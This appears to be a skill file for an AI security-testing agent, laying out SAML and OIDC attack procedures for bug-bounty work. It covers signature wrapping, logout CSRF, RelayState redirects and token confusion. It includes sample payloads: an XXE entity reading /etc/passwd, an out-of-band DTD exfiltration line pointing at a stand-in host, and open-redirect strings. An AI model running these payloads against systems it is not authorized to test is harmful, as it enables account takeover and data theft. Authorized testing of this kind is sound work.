---
name: saml-oidc-deepdive
description: "SAML/OIDC attacks: signature wrapping, XXE, RelayState, SLO"
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [security, saml, oidc, sso, xxsw, web]
    related_skills: [auth-bypass, api-hacking, bug-bounty-reporting]
---

# SAML / OIDC Deep-Dive

SSO exploitation at the XML/token layer beneath auth-bypass's surface checks: XSW, SAML XXE, SLO abuse, RelayState redirects, OIDC aud/iss/azp confusion, hybrid-flow leaks.

## When to Use
- Federation: `SAMLRequest`/`SAMLResponse` POSTs, ACS URLs, `RelayState`, metadata XML; IdPs/SPs (Okta, ADFS, Keycloak, Shibboleth, Azure AD).
- OIDC/OAuth2: `/token`, `/userinfo`, `id_token`, hybrid `code id_token` flows.

## Procedure

1. **Capture and decode the SAML exchange.** Grab the base64 `SAMLResponse` from the ACS POST, inflate/decode (DEFLATE in redirect binding, raw XML in POST binding). Map IdP, SP, ACS URL, NameID, conditions, Audience, signature structure (signed element, Reference URI). SAMLExtractor (`samled harvest`/`analyze`) lists assertions and duplicated IDs — XSW fuel. *Check:* decoded XML showing signed element ID + Reference URI.

2. **XML Signature Wrapping (XSW 1-8).** Keep the signed element intact so the signature validates, but make the parser read attacker content as the Assertion:
   - XSW1: signed Assertion duplicated in a wrapper's `Extensions`; evil assertion first.
   - XSW2: wrapper after the original; original inside wrapper's `Subject/SubjectConfirmation`.
   - XSW3/4: original in wrapper's `SubjectConfirmationData`/`Advice`; evil Assertion on top.
   - XSW5/6: original into wrapper `Signature/Object`, or evil element before the Response's Signature.
   - XSW7: original in Response `Extensions`; XSW8: original under evil wrapper's `Signature/Object`.
   - Variants: duplicate the whole *Response* (some SPs validate one); NameID comment smuggling — `admin@corp.com<!--x-->.evil.com` — signature and NameID extraction serialize differently (Shibboleth split-interpretation). Tools: WS-Attacker (Java GUI, XSW suite), SAML Raider Burp ext. Loop all wrapping positions, re-POSTing each. *Check:* session whose principal differs from anything the IdP signed — quote decoded POST body and the app's identity page.

3. **XXE inside SAML.** Pre-signed requests (`AuthnRequest`, attribute queries, metadata upload) often parse unhardened. Send `<!DOCTYPE AuthnRequest [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`, reference `&xxe;` in an echoed attribute. No reflection → OOB: external DTD parameter-entity exfil (`<!ENTITY % d SYSTEM "http://you/evil.dtd">%d;`) or blind `http://` resolution. XXE also strips signatures: entity overwrite of the Signature node leaves unsigned content the SP accepts.

4. **SLO logout abuse.** Single Logout is an unauthenticated redirect chain (IdP↔SP LogoutRequest/Response, RelayState). (a) Deauth CSRF — capture the victim SP's logout `SAMLRequest` URL, deliver it to any logged-in user (img/link); no InResponseTo/session-index binding = silent logout, chains into session fixation and forced re-auth. (b) IdP skips LogoutResponse signature validation → forge "logout succeeded" and watch the session die. *Check:* session invalidated by an action the victim never took; quote the forged URL and pre/post cookies.

5. **RelayState / redirect injection.** RelayState is echoed by IdP and SP into later redirects — open redirect on a trusted domain. Inject `https://evil.tld`, `//evil.tld`, `%2F%2Fevil.tld`, `https:evil.tld` on SP-initiated landings and post-logout redirects; also test RelayState echoed into HTML (reflected XSS in a param nobody encodes). *Check:* Location or landing URL off-domain, quoted verbatim.

6. **OIDC token confusion.** Decode `id_token`, attack claim trust: (a) `aud` — token minted for client A accepted by client B when the RP skips aud validation; replay a first-party client's token elsewhere. (b) `iss` — RP doesn't pin discovery: point iss at your domain serving a matching `/.well-known/openid-configuration` + JWKS with your keys. (c) `azp` — missing azp checks let a public-client token work at another RP. (d) Hybrid flow: `response_type=code id_token`/`code token` returns `access_token` in the URL fragment, leaking via Referer/extensions/intermediaries; also test cross-flow tokens and dropped/reused `state`/`nonce`. Enumerate clients via `.well-known` and dynamic registration if open.

## Pitfalls
- Expired NotOnOrAfter kills everything — rewrap with fresh captures; replay caches reject reused Assertion IDs, so stale payloads look like failed attacks.
- Wrapping fails silently when the SP validates the whole-Response signature or `Destination`/`Recipient` — check metadata `WantAssertionsSigned`, pick the wrapped element accordingly.
- Decode order differs by binding: redirect = deflate→base64→urlencode, POST = base64 only; wrong order looks like WAF blocking.
- iss-confusion needs a valid TLS cert for the lookalike issuer (discovery fails on plain HTTP); LE certs are free — plan the domain first.
- SLO/RelayState findings rate low alone; chain logout CSRF + session fixation + attacker-IdP re-auth. Record per-client config differences — the vuln is usually one client's settings.

## Verification (MANDATORY)
1. Reproduce from zero in a fresh session: re-capture, re-wrap, re-POST; quote raw output (decoded XML + identity page / 302 Location) — tool-UI summaries don't count.
2. Negative control: same payload shape against the untampered response — SP must reject or log in as the original user; proves your wrap flipped it.
3. Artifact check: re-run after 60s and after a full re-login — replay caches and one-time IDs fake success; must reproduce on newly minted assertions/tokens.
4. Classify each finding CONFIRMED (raw evidence quoted) or REJECTED (why: Response-level signature, Destination validated, aud enforced); delete REJECTED items from the report draft.

## Handoff
- `auth-bypass` — non-federation auth surface: default creds, session cookies, MFA bypass.
- `jwt-deepdive` — OIDC tokens are JWTs: alg confusion, kid injection, JWKS tricks.
- `api-hacking` — token endpoints, dynamic client registration, federated-route IDOR.
- `bug-bounty-reporting` — report confirmed SSO findings with decoded-XML evidence.
